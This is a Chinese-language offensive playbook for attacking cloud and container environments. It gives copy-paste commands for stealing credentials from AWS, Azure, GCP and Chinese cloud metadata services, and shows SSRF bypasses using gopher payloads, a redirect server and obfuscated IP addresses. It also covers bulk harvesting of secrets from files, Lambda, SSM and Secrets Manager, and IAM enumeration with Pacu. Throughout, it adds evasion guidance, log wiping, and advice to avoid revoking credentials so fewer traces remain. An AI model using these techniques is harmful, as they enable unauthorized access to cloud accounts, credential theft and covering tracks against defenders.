# CLOUD-CONTAINER-OPS — 云与容器攻击 + 持久化作战卡

> **本卡定位**：云控制面（IAM / STS / Entra ID / K8s API）与容器运行时的"取凭据 → 枚举 → 提权 → 持久化 → 留痕判定 → 清理"闭环。每条手法给前置条件、可直接粘贴的完整命令、成功判据、CloudTrail / Azure Activity / K8s audit 的判定字段、清理命令五件套。
> **本卡定位**：目标不是"打进去一个点"，是拿到账号根等价权限后留下**不新建对象、可远程唤醒、跨账号可用**的通道；每节末尾给出该平台最不容易被发现的持久化并说明理由。
> **本卡定位**：命令全部为真实 CLI 形态（aws-cli v2 / az / kubectl / docker / curl），占位符统一写作 `<尖括号>`，替换即用；审计字段先看第八章对照表，落地手法前先确认目标平台的日志开关状态。

---

## 目录

| 章 | 内容 | 手法编号 |
|---|---|---|
| 一 | 云元数据与初始凭据（AWS / Azure / GCP / 阿里云 / 腾讯云 / SSRF 链） | 1–5 |
| 二 | AWS 攻击面（凭据发现、枚举、10 条提权、S3、横向、持久化 6 种） | 6–11 |
| 三 | Azure / Entra ID（枚举、提权、持久化） | 12–14 |
| 四 | K8s 攻击（侦察、容器内 → 集群、逃逸 8 种、提权到 cluster-admin、持久化） | 15–19 |
| 五 | 容器 / 镜像供应链（registry、Dockerfile、CI/CD、签名缺失） | 20–23 |
| 六 | Serverless（Lambda、Function URL / API Gateway） | 24–25 |
| 七 | 云侧持久化对比表 | 汇总 |
| 八 | 检测与规避（三平台审计字段对照 + 日志破坏） | 汇总 |

---

## 一、云元数据与初始凭据

元数据服务的价值只有一句话：**一次 HTTP GET 换一份云控制面凭据**。这一章按"直读 → 带鉴权头 → 拿 token 换资源"的难度递增顺序排，最后给 SSRF 打不通 IMDSv2 时的完整绕法。

### 1. AWS IMDSv1 / IMDSv2

**前置条件**：从目标 EC2（或 SSRF、或容器内逃逸后的网络命名空间）能访问 `169.254.169.254`；实例挂了 IAM role（instance profile）。IMDSv1 只需 GET；IMDSv2 强制 PUT 拿 token + 后续请求带 `X-aws-ec2-metadata-token` 头。

**完整命令**

```bash
# --- IMDSv1：直读，一条命令出三件套 ---
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
# 返回 role 名，例如 ec2-app-prod-role，下一步取凭据
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-app-prod-role

# 一步到位（角色名未知也能自动取）
R=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$R
```

```bash
# --- IMDSv2：先 PUT 换 token（TTL 上限 21600 秒）---
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
```

```bash
# --- 同步取实例身份、账号、user-data、网络位置 ---
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-id
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/placement/region
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/dynamic/instance-identity/document
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data          # 常直接带 bootstrap 凭据
curl -s http://169.254.169.254/latest/meta-data/network/interfaces/macs/
```

```bash
# --- ECS / EKS Pod Identity / EKS IRSA 三个变体（不走 169.254.169.254）---
# ECS Fargate：
curl -s http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
# ECS 任意 FULL_URI 形式：
curl -s -H "Authorization: $AWS_CONTAINER_AUTHORIZATION_TOKEN" "$AWS_CONTAINER_CREDENTIALS_FULL_URI"
# EKS Pod Identity（2023 后的新链路）：
curl -s -H "Authorization: $(cat $AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE)" http://169.254.170.23/v1/credentials
# EKS IRSA（web identity，注意 token 文件路径由环境变量给出）：
cat $AWS_WEB_IDENTITY_TOKEN_FILE | head -c 200
aws sts assume-role-with-web-identity --role-arn $AWS_ROLE_ARN \
  --role-session-name irsa --web-identity-token file://$AWS_WEB_IDENTITY_TOKEN_FILE
```

```bash
# --- 拿到凭据后立即验证 + 落到独立 profile（不要污染默认 profile）---
aws configure set aws_access_key_id     "<AccessKeyId>"     --profile loot
aws configure set aws_secret_access_key "<SecretAccessKey>" --profile loot
aws configure set aws_session_token     "<Token>"           --profile loot
aws configure set region                "<region>"          --profile loot
AWS_PROFILE=loot aws sts get-caller-identity
AWS_PROFILE=loot aws sts get-session-token --duration-seconds 129600   # 临时凭据续命成 36h
```

**判断成功**：`sts get-caller-identity` 返回的 ARN 形如 `arn:aws:sts::<acct>:assumed-role/<role>/i-0abc...`；`Expiration` 字段晚于当前时间。若 ARN 是 `arn:aws:iam::<acct>:user/...`，说明拿到的是长期密钥（价值更高，写在 user-data 里的常见）。

**审计日志特征**
- 元数据 GET/PUT **本身不进 CloudTrail**——这是它最好用的地方。
- 唯一痕迹在**后续 API 调用**：`userIdentity.type = AssumedRole`、`userIdentity.arn` 里的 session name 就是实例 ID（`i-0abc...`），`sourceIPAddress` 是实例的公网 IP 或 NAT 出口 IP。攻击者从自己机器用这份凭据时，`sourceIPAddress` 与实例 IP 不一致 = 高置信告警。
- ECS/EKS 变体在 CloudTrail 里表现为 `userIdentity.sessionContext.sessionIssuer` 指向 task role / pod identity role，session name 是 task-id 或 pod 名。

**清理**
```bash
aws configure --profile loot list >/dev/null 2>&1
rm -f ~/.aws/credentials.loot
# 破坏性最小收尾：让这份临时凭据自然过期，不要调 sts:RevokeSession ——该 API 只在部分场景生效且会额外留一条记录
# 若已在实例上落盘：删掉 /tmp 下的导出文件
rm -f /tmp/.c /tmp/creds.json
```

### 2. Azure IMDS（managed identity token）

**前置条件**：目标 Azure VM / VMSS / App Service / AKS（workload identity 走的是另一条链路）开了 system-assigned 或 user-assigned managed identity；能访问 `169.254.169.254`。请求必须带 `Metadata: true` 头（这是它的主要防护，SSRF 通常没法打自定义头，见第 5 条的绕法）。

**完整命令**

```bash
# 实例信息全量（含 resourceId、location、VM size、tags）
curl -s -H Metadata:true "http://169.254.169.254/metadata/instance?api-version=2021-02-01" | jq .

# 只取 resourceId（后面拿 token 要用它做 resource 或 claim 校验）
curl -s -H Metadata:true "http://169.254.169.254/metadata/instance/compute/resourceId?api-version=2021-02-01&format=text"
```

```bash
# --- 换 ARM token（管理面，价值最高）---
TOKEN_ARM=$(curl -s -H Metadata:true \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F" \
  | jq -r .access_token)
az account show --access-token "$TOKEN_ARM"      # az 支持直接吃裸 token
curl -s -H "Authorization: Bearer $TOKEN_ARM" \
  "https://management.azure.com/subscriptions?api-version=2022-12-01" | jq '.value[].subscriptionId'
```

```bash
# --- 换 Graph token（目录面：用户、组、应用、角色）---
TOKEN_GRAPH=$(curl -s -H Metadata:true \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fgraph.microsoft.com%2F" | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN_GRAPH" "https://graph.microsoft.com/v1.0/me" | jq .
curl -s -H "Authorization: Bearer $TOKEN_GRAPH" "https://graph.microsoft.com/v1.0/organization" | jq '.value[0].verifiedDomains'

# --- 换 Key Vault / Storage / ARM 其它 audience ---
for R in https://vault.azure.net https://storage.azure.com https://graph.microsoft.com https://management.azure.com; do
  T=$(curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=$R" | jq -r .access_token)
  echo "== $R =="; echo "$T" | cut -d. -f2 | base64 -d 2>/dev/null | jq -c '{aud,roles,upn,oid}' 2>/dev/null
done
```

```bash
# --- 指定 user-assigned identity（多 MI 时挑权限大的那个）---
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/&client_id=<mi-client-id>" | jq -r .access_token
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/&object_id=<mi-object-id>" | jq -r .access_token
```

```bash
# --- Key Vault 直取（ARM token 换成 vault audience 后打数据面）---
curl -s -H "Authorization: Bearer $TOKEN_KV" \
  "https://<vault>.vault.azure.net/secrets?api-version=7.4" | jq '.value[].id'
curl -s -H "Authorization: Bearer $TOKEN_KV" \
  "https://<vault>.vault.azure.net/secrets/<name>?api-version=7.4" | jq -r .value
```

**判断成功**：token 的 JWT payload 里 `aud` 对得上目标资源、`exp` 未过期、`roles` 数组非空（如 `Contributor`、`User Access Administrator`、`Directory.Read.All`）。`oid` 就是 MI 的 objectId，后面做 role assignment 会用到。

**审计日志特征**
- IMDS 取 token **不进 Azure Activity Log**，也不进 Entra 登录日志（MI 的 token 请求在 Entra 侧体现为 `Service Principal Sign-in`，`appId` = MI 的 client id，`ipAddress` = VM 的出口 IP）。
- 后续调用的痕迹：Activity Log 的 `callerIpAddress` 与 MI 所在 VM 的出口 IP 不符；`properties.identity` 显示 `claim` 为 MI 的 objectId；Graph 侧 `Microsoft Graph Activity Logs` 记 `servicePrincipalId`。
- 高置信信号：同一 MI 在极短时间内出现在两个地理位置的 `callerIpAddress`。

**清理**
```bash
unset TOKEN_ARM TOKEN_GRAPH TOKEN_KV
rm -f ~/.azure/accessTokens.json      # az 会把 token 缓存到这里
az account clear
# 若已用 MI 建了资源：按资源组整组删（比逐个删干净）
az group delete --name <rg> --yes --no-wait
```

### 3. GCP metadata（Metadata-Flavor: Google）

**前置条件**：目标是 GCE 实例 / GKE node / Cloud Run（`metadata.google.internal` 或 `169.254.169.254` 都可）；请求必须带 `Metadata-Flavor: Google` 头。GKE Workload Identity 环境下 `default` SA 就是 KSA 绑定的 GSA。

**完整命令**

```bash
# 平台确认（不带头的请求会被 403 挡掉，这本身是探测器）
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/" -w '\n%{http_code}\n'

# 列 SA、拿默认 SA 的 access token
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

```bash
# 一步取 token 落变量，直接打 resourcemanager
GTOK=$(curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" | jq -r .access_token)
curl -s -H "Authorization: Bearer $GTOK" "https://cloudresourcemanager.googleapis.com/v1/projects" | jq '.projects[].projectId'
curl -s -H "Authorization: Bearer $GTOK" "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=$GTOK" | jq .

# 全部 scopes（判断能碰哪些 API）
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes"

# 实例属性 + SSH key（自定义 metadata 里常放 SSH 公钥、启动脚本、明文配置）
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true" | jq .
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/attributes/startup-script"
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/network-interfaces/0/access-configs/0/external-ip"

# Service account 的签名 JWT（metadata 侧支持 signJwt / signBlob，可自签任意 sub 的 SA token）
curl -s -H "Metadata-Flavor: Google" -X POST \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/sign-jwt?audiences=https://example.com&expiresIn=3600"
```

**判断成功**：`tokeninfo` 返回 `scope` 列表；`projects.list` 能列出项目说明至少有 `resourcemanager.projects.get`；`sign-jwt` 返回 `signedJwt` 说明可以伪造任意 audience 的 SA JWT（这是 GCP 侧的黄金路径：拿它换 `https://www.googleapis.com/oauth2/v4/token` 的 SA impersonation token，进而遍历整个项目）。

**审计日志特征**：metadata 访问本身不进 Cloud Audit Logs；后续 `cloudresourcemanager.googleapis.com`、`iam.googleapis.com` 的 `protoPayload.authenticationInfo.principalEmail` = SA email，`requestMetadata.callerIp` = 实例出口 IP。`signJwt` 会在 `iamcredentials.googleapis.com` 或 `Service Account Credentials API` 侧留 `GenerateJwt` / `SignJwt` 日志。

**清理**
```bash
unset GTOK
rm -f ~/.config/gcloud/credentials.db ~/.config/gcloud/access_tokens.db
gcloud auth revoke --all 2>/dev/null
```

### 4. 阿里云 / 腾讯云 / 华为云元数据

**前置条件**：阿里云 ECS/ACK pod 访问 `100.100.100.200`（无自定义头、无 token，直读）；腾讯云 CVM/TKE 访问 `metadata.tencentyun.com`；华为云访问 `169.254.169.254/openstack/latest/meta_data.json`。三家都是**无鉴权 GET**，SSRF 一步到位。

**完整命令（阿里云）**

```bash
curl -s http://100.100.100.200/latest/meta-data/                          # 目录
curl -s http://100.100.100.200/latest/meta-data/instance-id
curl -s http://100.100.100.200/latest/meta-data/region-id
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/  # 列 role
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/<role-name>
curl -s http://100.100.100.200/latest/user-data                            # 常含 OSS AK / DB 密码
curl -s http://100.100.100.200/latest/meta-data/network/interfaces/macs/
```

```bash
# --- ACK / 容器内 RRSA（OIDC 换 STS）---
echo $ALIBABA_CLOUD_ROLE_ARN $ALIBABA_CLOUD_OIDC_PROVIDER_ARN $ALIBABA_CLOUD_OIDC_TOKEN_FILE
cat $ALIBABA_CLOUD_OIDC_TOKEN_FILE | head -c 300
aliyun sts AssumeRoleWithOIDC --RoleArn "$ALIBABA_CLOUD_ROLE_ARN" \
  --OIDCProviderArn "$ALIBABA_CLOUD_OIDC_PROVIDER_ARN" \
  --OIDCToken "$(cat $ALIBABA_CLOUD_OIDC_TOKEN_FILE)" \
  --RoleSessionName rrsa
```

```bash
# --- 阿里云凭据落地 + 验证 ---
aliyun configure set --profile loot \
  --access-key-id "<AccessKeyId>" --access-key-secret "<AccessKeySecret>" --sts-token "<SecurityToken>" --region "<region>"
aliyun --profile loot sts GetCallerIdentity
aliyun --profile loot ram ListUsers
aliyun --profile loot ram ListPoliciesForUser --UserName "<u>"
```

**完整命令（腾讯云）**

```bash
curl -s http://metadata.tencentyun.com/latest/meta-data/
curl -s http://metadata.tencentyun.com/latest/meta-data/instance-id
curl -s http://metadata.tencentyun.com/latest/meta-data/placement/region
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/<role-name>
curl -s http://metadata.tencentyun.com/latest/user-data
# TKE 侧（ServiceAccount 绑 CAM role 时走企业微信/内网 metadata 同一入口）
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/ | tee /tmp/tke-role
```

```bash
# 腾讯云 CLI 落地
tccli configure set --profile loot secretId "<SecretId>" --profile loot
tccli sts GetCallerIdentity --profile loot
tccli cam ListUsers --profile loot
tccli cam ListAttachedUserPolicies --Uin <uin> --profile loot
```

```bash
# --- 华为云（OpenStack 元数据，附带 AK/SK 的场景多）---
curl -s http://169.254.169.254/openstack/latest/meta_data.json | jq .
curl -s http://169.254.169.254/openstack/latest/user_data
curl -s http://169.254.169.254/latest/meta-data/
```

**判断成功**：阿里云返回 JSON 里 `AccessKeyId` / `AccessKeySecret` / `SecurityToken` 三件套齐全，且 `Expiration` 在未来；`sts GetCallerIdentity` 返回 `Arn` 形如 `acs:ram::<uid>:assumed-role/<role>/<session>`。腾讯云返回 `TmpSecretId` / `TmpSecretKey` / `Token`，`GetCallerIdentity` 返回 `Arn` 形如 `qcs::cam::uin/<uin>:uin/<uin>`。

**审计日志特征**：阿里云 ActionTrail 记 `AssumeRole`（`eventName`、`userIdentity.arn`、`sourceIpAddress`）。元数据读取不进 ActionTrail。腾讯云 CloudAudit 记 `AssumeRole`；`sourceIpAddress` 与实例公网 IP 不一致是告警点。华为云 CTS 记 `sts::assumeRole`。

**清理**
```bash
rm -f ~/.aliyun/config.json.bak ~/.tccli/loot.credential
aliyun configure delete --profile loot 2>/dev/null
unset TENCENTCLOUD_SECRET_ID TENCENTCLOUD_SECRET_KEY TENCENTCLOUD_TOKEN
# 阿里云/腾讯云临时凭据同样靠自然过期收尾，别去调 RevokeSecurityToken 类 API（额外留痕）
```

### 5. SSRF → 元数据 → 临时凭据完整链

**前置条件**：目标应用存在回显型 SSRF（能读响应体最好，盲 SSRF 只能靠时间/错误差）；出网到链路本地地址未被 egress 策略拦截；目标跑在云主机上。四种典型阻断点与对应绕法：`Metadata: true` 头、`Metadata-Flavor: Google` 头、`X-aws-ec2-metadata-token` 头（IMDSv2 强制 PUT）、`Host` 白名单。

**完整命令**

```bash
# --- 步骤 0：确认平台（顺序探，看哪个先回 200）---
for U in "http://169.254.169.254/latest/meta-data/" \
         "http://metadata.google.internal/computeMetadata/v1/" \
         "http://100.100.100.200/latest/meta-data/" \
         "http://metadata.tencentyun.com/latest/meta-data/"; do
  curl -s -o /dev/null -w "%{http_code} $U\n" --max-time 4 "$U"
done
```

```bash
# --- 步骤 1：自定义头绕法（SSRF 允许注入 header 时）---
# AWS IMDSv2：
curl -s "http://<ssrf>/?url=http://169.254.169.254/latest/api/token" \
     --data-urlencode "X-aws-ec2-metadata-token-ttl-seconds: 21600"       # 视 SSRF 实现，有的只透传 GET 参数
# GCP / Azure：找 SSRF 里能控制 header 的参数（常见名：headers、header、h、X-Forwarded-*、content-type 注入点）
curl -s "http://<ssrf>/?url=http://169.254.169.254/metadata/identity/oauth2/token%3Fapi-version%3D2018-02-01%26resource%3Dhttps%3A%2F%2Fmanagement.azure.com%2F&header=Metadata:true"
```

```bash
# --- 步骤 2：gopher 打 IMDSv2 的 PUT（SSRF 只允许 http 协议但支持 gopher 时）---
# payload：PUT /latest/api/token HTTP/1.1 + Host + TTL 头
gopher://169.254.169.254:80/_PUT%20/latest/api/token%20HTTP/1.1%0d%0aHost:%20169.254.169.254%0d%0aX-aws-ec2-metadata-token-ttl-seconds:%2021600%0d%0a%0d%0a
# 拿到 token 后第二轮用 GET 带 X-aws-ec2-metadata-token（同样用 gopher 手搓）
gopher://169.254.169.254:80/_GET%20/latest/meta-data/iam/security-credentials/HTTP/1.1%0d%0aHost:%20169.254.169.254%0d%0aX-aws-ec2-metadata-token:%20<TOKEN>%0d%0a%0d%0a
```

```bash
# --- 步骤 3：302 跳转保住方法（SSRF 后端 curl -L 时 307/308 保方法、301/302 会把 POST 转 GET）---
# 自建跳转：307 → 169.254.169.254/latest/api/token，让后端替你发 PUT
python3 - <<'EOF'
import http.server, socketserver
class H(http.server.BaseHTTPRequestHandler):
    def do_PUT(self):
        self.send_response(307)
        self.send_header("Location", "http://169.254.169.254/latest/api/token")
        self.end_headers()
    do_POST = do_PUT
socketserver.TCPServer(("0.0.0.0", 8000), H).serve_forever()
EOF
```

```bash
# --- 步骤 4：地址混淆绕黑名单（十进制/八进制/十六进制/IPv6/DNS 重绑定）---
curl -s "http://<ssrf>/?url=http://2852039166/latest/meta-data/"                     # 169.254.169.254 的十进制
curl -s "http://<ssrf>/?url=http://0xA9FEA9FE/latest/meta-data/"                     # 十六进制
curl -s "http://<ssrf>/?url=http://0251.0376.0251.0376/latest/meta-data/"            # 八进制
curl -s "http://<ssrf>/?url=http://[::ffff:169.254.169.254]/latest/meta-data/"       # IPv4-mapped IPv6
curl -s "http://<ssrf>/?url=http://169.254.169.254.nip.io/latest/meta-data/"         # 权威 DNS 指回来
# DNS 重绑定：把解析先指向公网过校验、再指向 169.254.169.254（ttl=0），配 rebind.network 类服务
```

```bash
# --- 步骤 5：凭据到手 → 全链验证（5 分钟内跑完，临时凭据 TTL 常 1h）---
export AWS_ACCESS_KEY_ID=<AK>; export AWS_SECRET_ACCESS_KEY=<SK>; export AWS_SESSION_TOKEN=<TOK>
aws sts get-caller-identity
aws iam list-attached-role-policies --role-name <role>
aws iam list-role-policies --role-name <role>
aws s3 ls
aws ec2 describe-instances --query 'Reservations[].Instances[].{id:InstanceId,ip:PublicIpAddress,role:IamInstanceProfile.Arn}' --output table
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text
aws ssm describe-parameters --query 'Parameters[].Name' --output text
```

**判断成功**：SSRF 响应体里出现 `AccessKeyId` 或 `access_token`；或者盲 SSRF 时后端行为改变（时间差 200–600ms 说明打到了链路本地直连，比公网绕一圈快）。

**审计日志特征**：SSRF → 元数据的读取**全程无日志**（这是这条链的核心价值）。唯一证据在 SCF/应用侧：Web 访问日志里出现内网地址参数（`url=http://169.254`、`url=2852039166`）；WAF 侧命中 `169.254`、`0xA9FEA9FE`、`100.100.100.200` 等特征串；VPC Flow Logs 里出现 `eni → 169.254.169.254:80` 的 ACCEPT 记录（**这是最可靠的检测点**：正常业务不打这个地址，抓到即刻定性）。云侧 API 侧见第 1/2/3 条的 `sourceIPAddress` 异常。

**清理**
```bash
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
rm -rf ~/.aws/cli/cache ~/.aws/sso/cache
# 目标侧清 WAF/访问日志里的探测记录（按第 8 章的日志清单做，注意 ALB/CloudFront 日志要单独清）
```

**→ 本节最不容易被发现的持久化**：**不给目标机器留任何东西，把凭据同步到攻击者自己的账号侧使用**。理由：元数据凭据是短期的，但角色可以被反复 "重新取用"——只要初始 access（SSRF 点 / 容器内 RCE）存活，凭据就能随时再生成一份新鲜的；机器上不落任何文件、不装任何 agent、不改任何配置，主机侧 EDR 和文件完整性监控全部无事发生，唯一可见的是 API 侧 `sourceIPAddress` 异常（用目标同区域的跳板机把出口 IP 对齐即可压到最低）。

---

## 二、AWS 攻击面

AWS 的攻击重心不在主机，全在 IAM 的策略语义上。这一章的排序原则：**先找凭据（比打漏洞便宜）→ 再枚举（把权限画成图）→ 再提权（找一条最短的写权限）→ 最后持久化（改现有对象、少建新对象）**。

### 6. 凭据发现（6 个落点）

**前置条件**：已在主机 / 容器 / 代码仓库里拿到任意执行权限，或已拿到一份只读 S3 权限（能翻代码仓库导出的桶）。

**完整命令**

```bash
# --- 落点 1：标准凭据文件（含 SSO 缓存、cli cache、config 里的 role_arn）---
cat ~/.aws/credentials ~/.aws/config 2>/dev/null
find / -maxdepth 6 \( -name credentials -o -name config \) -path "*/.aws/*" 2>/dev/null
ls -la ~/.aws/sso/cache ~/.aws/cli/cache 2>/dev/null && cat ~/.aws/cli/cache/*.json 2>/dev/null | jq -r '.Credentials.AccessKeyId'

# --- 落点 2：环境变量（CI runner、容器、systemd unit、k8s secret 挂载）---
env | grep -Ei 'AWS_|AMAZON|SECRET|TOKEN' | sort
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -Ei 'AWS_(ACCESS|SECRET|SESSION)' | sort -u
grep -rEi 'AWS_ACCESS_KEY_ID|aws_secret_access_key' /etc /opt /srv /home /root 2>/dev/null | head -50
grep -rEi 'AKIA[0-9A-Z]{16}' / --include='*' 2>/dev/null | head -30     # 长期密钥指纹

# --- 落点 3：EC2 user-data（bootstrap 常把密钥写进脚本）---
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data
cat /var/lib/cloud/instances/*/user-data.txt 2>/dev/null
cat /var/log/cloud-init-output.log 2>/dev/null | grep -Ei 'AKIA|secret|password'
```

```bash
# --- 落点 4：Lambda 环境变量（拿 GetFunctionConfiguration 就能读）---
aws lambda list-functions --query 'Functions[].FunctionName' --output text | tr '\t' '\n' | while read F; do
  echo "== $F"; aws lambda get-function-configuration --function-name "$F" \
    --query 'Environment.Variables' --output json
done

# --- 落点 5：SSM Parameter Store / Secrets Manager 批量翻 ---
aws ssm describe-parameters --query 'Parameters[].[Name,Type]' --output text
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption \
  --query 'Parameters[].[Name,Value]' --output text
aws secretsmanager list-secrets --query 'SecretList[].[Name,ARN]' --output text | \
  while read N A; do aws secretsmanager get-secret-value --secret-id "$A" --query SecretString --output text; done

# --- 落点 6：代码仓库 / 镜像层 / CI 配置 ---
aws codecommit list-repositories --query 'repositories[].repositoryName' --output text
git log -p --all 2>/dev/null | grep -Ei 'AKIA[0-9A-Z]{16}' | head
docker history --no-trunc <image> | grep -Ei 'AKIA|ARG |ENV ' 
tar -xOf image.tar manifest.json 2>/dev/null | jq .
for L in $(tar -tf image.tar | grep layer.tar); do tar -xOf image.tar "$L" 2>/dev/null | strings | grep -E 'AKIA[0-9A-Z]{16}'; done
cat .github/workflows/*.yml .gitlab-ci.yml Jenkinsfile 2>/dev/null | grep -Ei 'secrets\.|AWS_|password'
```

```bash
# --- 顺带：CodeBuild / Amplify / ECS task definition 里的明文变量 ---
aws codebuild list-projects --query 'projects[]' --output text | tr '\t' '\n' | while read P; do
  aws codebuild batch-get-projects --names "$P" --query 'projects[].[name,environment.environmentVariables]' --output json; done
aws ecs list-task-definitions --query 'taskDefinitionArns[]' --output text | tr '\t' '\n' | while read T; do
  aws ecs describe-task-definition --task-definition "$T" --query 'taskDefinition.containerDefinitions[].environment' --output json; done
```

**判断成功**：`aws sts get-caller-identity` 对每个候选 key 都能回 ARN；`AKIA` 开头 = 长期密钥（无过期，价值顶级）；`ASIA` 开头 = 临时（看 `Expiration`）。

**审计日志特征**：读凭据文件本身无日志。批量读取类调用会在 CloudTrail 留：`lambda:GetFunctionConfiguration`（高频 = 批量翻函数）、`ssm:GetParametersByPath`、`secretsmanager:GetSecretValue`（**这是最刺眼的一条，默认就有记录且带 `requestParameters.secretId`**）、`codecommit:ListRepositories`。检测规则：单主体 5 分钟内 `GetSecretValue` > 20 次即定性。

**清理**
```bash
# 主机侧：恢复被读文件时间戳意义不大，重点是删自己产生的临时文件
rm -f /tmp/.env.bak /tmp/secrets.json
# 云端：如果自己建过任何辅助资源（EC2/SSM 参数/临时函数），逐个删
aws ssm delete-parameter --name "<name>"
```

### 7. 权限枚举（get-caller-identity → enumerate-iam → Pacu）

**前置条件**：手上有一份可用凭据（哪怕是只有 `sts:GetCallerIdentity` 的最小权限）。枚举本身是"用无副作用的只读调用把权限画成图"，能列多少取决于 policy 允许的 `List*` / `Get*` / `Describe*`。

**完整命令**

```bash
# --- 第一步：身份四要素（永不失败，任何凭据都能调）---
aws sts get-caller-identity
aws iam get-user 2>/dev/null || echo "not an IAM user"
aws iam list-attached-user-policies --user-name <u> 2>/dev/null
aws iam list-user-policies --user-name <u> 2>/dev/null
aws iam list-groups-for-user --user-name <u> 2>/dev/null
aws iam list-attached-role-policies --role-name <r> 2>/dev/null
aws iam list-role-policies --role-name <r> 2>/dev/null
```

```bash
# --- 第二步：enumerate-iam 暴力探权限（约 100 个只读调用，2 分钟出结果）---
pip install enumerate-iam
enumerate-iam --access-key <AK> --secret-key <SK> --session-token <TOK>
# 输出三段：Valid permissions / Invalid permissions / Unauthenticated
# 只跑亮点：把结果里 Valid 的 eventName 全部收集，喂给提权匹配
```

```bash
# --- 第三步：Pacu（模块化，whoami + 提权路径匹配 + 数据面枚举）---
pip install pacu
pacu
# (Pacu) > import_keys loot
# (Pacu) > whoami
# (Pacu) > run iam__enum_permissions
# (Pacu) > run iam__enum_users_roles_policies_groups
# (Pacu) > run iam__privesc_scan --offline        # 只做本地策略分析，不打 API，噪音为零
# (Pacu) > run iam__privesc_scan                   # 在线校验每条路径是否真可执行
# (Pacu) > run ec2__enum ; s3__enum ; lambda__enum ; secrets__enum
# (Pacu) > exec --session <s> --command "aws sts get-caller-identity"
```

```bash
# --- 第四步：手工把策略画成"可写资源"清单（比工具输出更好用）---
for P in $(aws iam list-attached-user-policies --user-name <u> --query 'AttachedPolicies[].PolicyArn' --output text); do
  V=$(aws iam get-policy --policy-arn "$P" --query 'Policy.DefaultVersionId' --output text)
  aws iam get-policy-version --policy-arn "$P" --version-id "$V" --query 'PolicyVersion.Document'
done
# 直接过滤"能写"的 action（提权面全在这一行里）
... | jq -r '..|.Action?|if type=="array" then .[] else . end' | sort -u | grep -Ei ':(\*|Create|Put|Update|Attach|Pass|Set|Add|Delete|Run|Invoke)'

# 关键高价值清单
aws iam list-users --query 'Users[].[UserName,CreateDate]' --output table
aws iam list-roles --query 'Roles[?starts_with(RoleName,`Organization`)].[RoleName,Arn]' --output table
aws organizations describe-organization 2>/dev/null
aws organizations list-accounts 2>/dev/null
```

**判断成功**：`enumerate-iam` 输出里至少有一条 `iam:CreatePolicyVersion` / `iam:PassRole` / `iam:AttachUserPolicy` / `iam:UpdateAssumeRolePolicy` / `sts:AssumeRole`——任意一条都是通向管理员的路。`iam__privesc_scan` 打出 `[!] Found potential privilege escalation path` 即命中。

**审计日志特征**：这一串全是 `List*` / `Get*`，CloudTrail 每条都记，但**默认告警规则几乎不覆盖**——这就是它好用的原因。真正会触发的模式是：单 `userIdentity` 在 10 分钟内出现 > 200 条不同 `eventName` 的只读调用（枚举指纹）；`iam:GetPolicyVersion` 连续读多个不同 policy 的 version；`enumerate-iam` 会产生大量 `AccessDenied`（`errorCode=AccessDenied` 突增是强信号，很多 SOC 的规则里都有这一条）。

